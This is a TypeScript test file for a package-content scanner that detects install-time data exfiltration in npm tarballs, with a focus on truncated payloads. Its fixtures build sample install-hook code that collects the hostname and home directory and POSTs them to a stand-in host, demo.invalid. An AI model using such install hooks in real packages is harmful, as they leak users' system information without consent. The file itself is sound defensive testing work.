import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { getLocale, setLocale } from '../src/cli/i18n.js';
import { formatReviewDecision } from '../src/cli/review-options.js';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { summarizeReviewCandidate } from '../src/scanner/review-queue.js';
import { classifySecurity, shouldFailCi } from '../src/scanner/security-policy.js';
import { SecurityLevel } from '../src/scanner/types.js';
import { makeTarball } from './helpers/package-tarball.js';

const filePath = 'package/sample.cjs';
const setup = [
  'const sys=require("node:os"), api=require("node:https");',
  'const a=sys.hostname(), b=sys.homedir(), url="https://demo.invalid/test";',
  'const raw=JSON.stringify({a,b});',
].join('\n')+'\n';
const post = (v: string, to='url') => 'fetch('+to+',{method:"POST",body:'+v+'});';
const cut = 'const piece=raw.substring(0,100);\n';
const open = 'const r=api.request(url,{method:"POST"});';
function check(body: string, module = false) {
  const archive = makeTarball([
    { path:'package/package.json', content:module ? '{"main":"sample.cjs"}' : '{"scripts":{"install":"node sample.cjs"}}' },
    { path:filePath, content:setup+body },
  ]);
  const result = analyzePackageTarball(archive), analysis = result.summary.startupAnalysis!;
  assert.equal(analysis.parsedFiles,1,body);
  const flow = result.findings.find(f=>f.ruleId==='content-startup-data-flow')?.startupFlow;
  assert.doesNotMatch(JSON.stringify([flow,analysis]),/demo\.invalid|piece|substring/);
  return { archive, result, analysis, flow, reasons:analysis.reviews.map(x=>x.reason) };
}

describe('uncertain inclusion in a string prefix', () => {
  it('reports the two locations for review without alleging any particular field was sent', async () => {
    const {archive,result,analysis,flow} = check(cut+post('JSON.stringify({piece})'));
    assert.equal(flow,undefined);
    assert.deepEqual(analysis.reviews,[{
      phase:'install',reason:'truncated-payload',location:{filePath,line:5},
      truncated:{cut:{filePath,line:4},sources:[{filePath,line:2,kind:'hostname'},{filePath,line:2,kind:'directory'}]},
    }]);
    assert.equal(classifySecurity(100,result.findings,result.summary),SecurityLevel.Unknown);
    assert.ok(shouldFailCi(SecurityLevel.Unknown));
    assert.deepEqual(await scanPackageTarball(archive),result);
    const row = summarizeReviewCandidate({id:'a'.repeat(64),level:'unknown',coverage:'complete',startup:analysis});
    assert.deepEqual(JSON.parse(row.summary).reviews,['truncated-payload']);
    assert.doesNotMatch(row.summary,/sample|hostname|directory|demo/);
    const prev = getLocale();
    try {
      for (const lang of ['zh','en'] as const) {
        setLocale(lang);
        const text = formatReviewDecision(analysis).join('\n');
        assert.match(text,/sample\.cjs:4.+sample\.cjs:5/);
        assert.match(text,lang==='en' ? /uncertain/ : /无法确认/);
      }
    } finally { setLocale(prev); }
  });

  it('preserves a review through common conversions and compatible clients', () => {
    for (const src of [
      post('raw.slice(0,8)'),post('raw.substr(0,24)'),post('(a+" "+b).substring(0,8)'),
      post('encodeURIComponent(piece)'),post('require("node:querystring").encode({piece})'),
      post('new URLSearchParams({piece})'),post('JSON.stringify({a,piece})'),
      'fetch(url+"?x="+piece)',open+'r.end(piece)',open+'r.setHeader("x",piece);r.end()',
      open+'r.write(a);r.end(piece)',open+'r.write(piece);r.end(a)',
      'api.request(url+"?x="+piece).end()',post('piece.slice(0,8)'),
    ]) {
      const {flow,reasons} = check(cut+src);
      assert.equal(flow,undefined,src);
      assert.deepEqual(reasons,['truncated-payload'],src);
    }
    const {analysis} = check(cut+post('piece'),true);
    assert.equal(analysis.reviews[0]?.phase,'module');
    assert.equal(analysis.deferredRuntimePaths,0);
  });

  it('excludes empty, structural, unobserved and ambiguous pieces', () => {
    for (const src of [
      post('raw.substring(0,0)'),post('raw.slice(0,6)'),post('raw.slice(2,9)'),post('raw.substr(0,-1)'),
      post('JSON.stringify({field:"some text",a,b}).slice(0,16)'),
      post('JSON.stringify({a,b,tag:123},["tag","b","a"]).substring(0,10)'),
      post('("marker"+raw).slice(0,6)'),post('raw.substring(0,unknown)'),post('raw.slice(-1,8)'),
      post('JSON.stringify({piece},["other"])'),post('JSON.stringify({a,b},["a"]).slice(0,25)'),
      post('piece','unknown'),post('piece','"http://localhost:80"'),'fetch(url+"#"+piece)',
      'const pick=raw.slice;'+post('pick(0,8)'),open+'r.setHeader("x",piece);r.removeHeader("x");r.end()',
      'const form=new URLSearchParams({piece});form.delete("piece");'+post('form'),
      'const other={piece};other.piece="fixed";'+post('JSON.stringify(other)'),open+'r.destroy();r.end(piece)',
      'console.log(piece)',
    ]) {
      const {flow,reasons} = check(cut+src);
      assert.equal(flow,undefined,src);
      assert.deepEqual(reasons,[],src);
    }
  });

  it('distinguishes identity transforms, later full writes and independent handles', () => {
    for (const src of [
      post('raw.slice()'),post('raw.substring(0,undefined)'),post('raw.substr(0)'),
      post('JSON.stringify({piece,a,b})'),open+'r.write(piece);r.write(a);r.end(b)',
      open+'r.write(raw);r.end(piece)',
    ]) {
      const {flow,reasons} = check(cut+src);
      assert.ok(flow,src);
      assert.deepEqual(reasons,[],src);
    }
    const separate = check(cut+open+'r.end(piece);api.request(url).end(raw);');
    assert.ok(separate.flow);
    assert.deepEqual(separate.reasons,['truncated-payload']);
  });
});
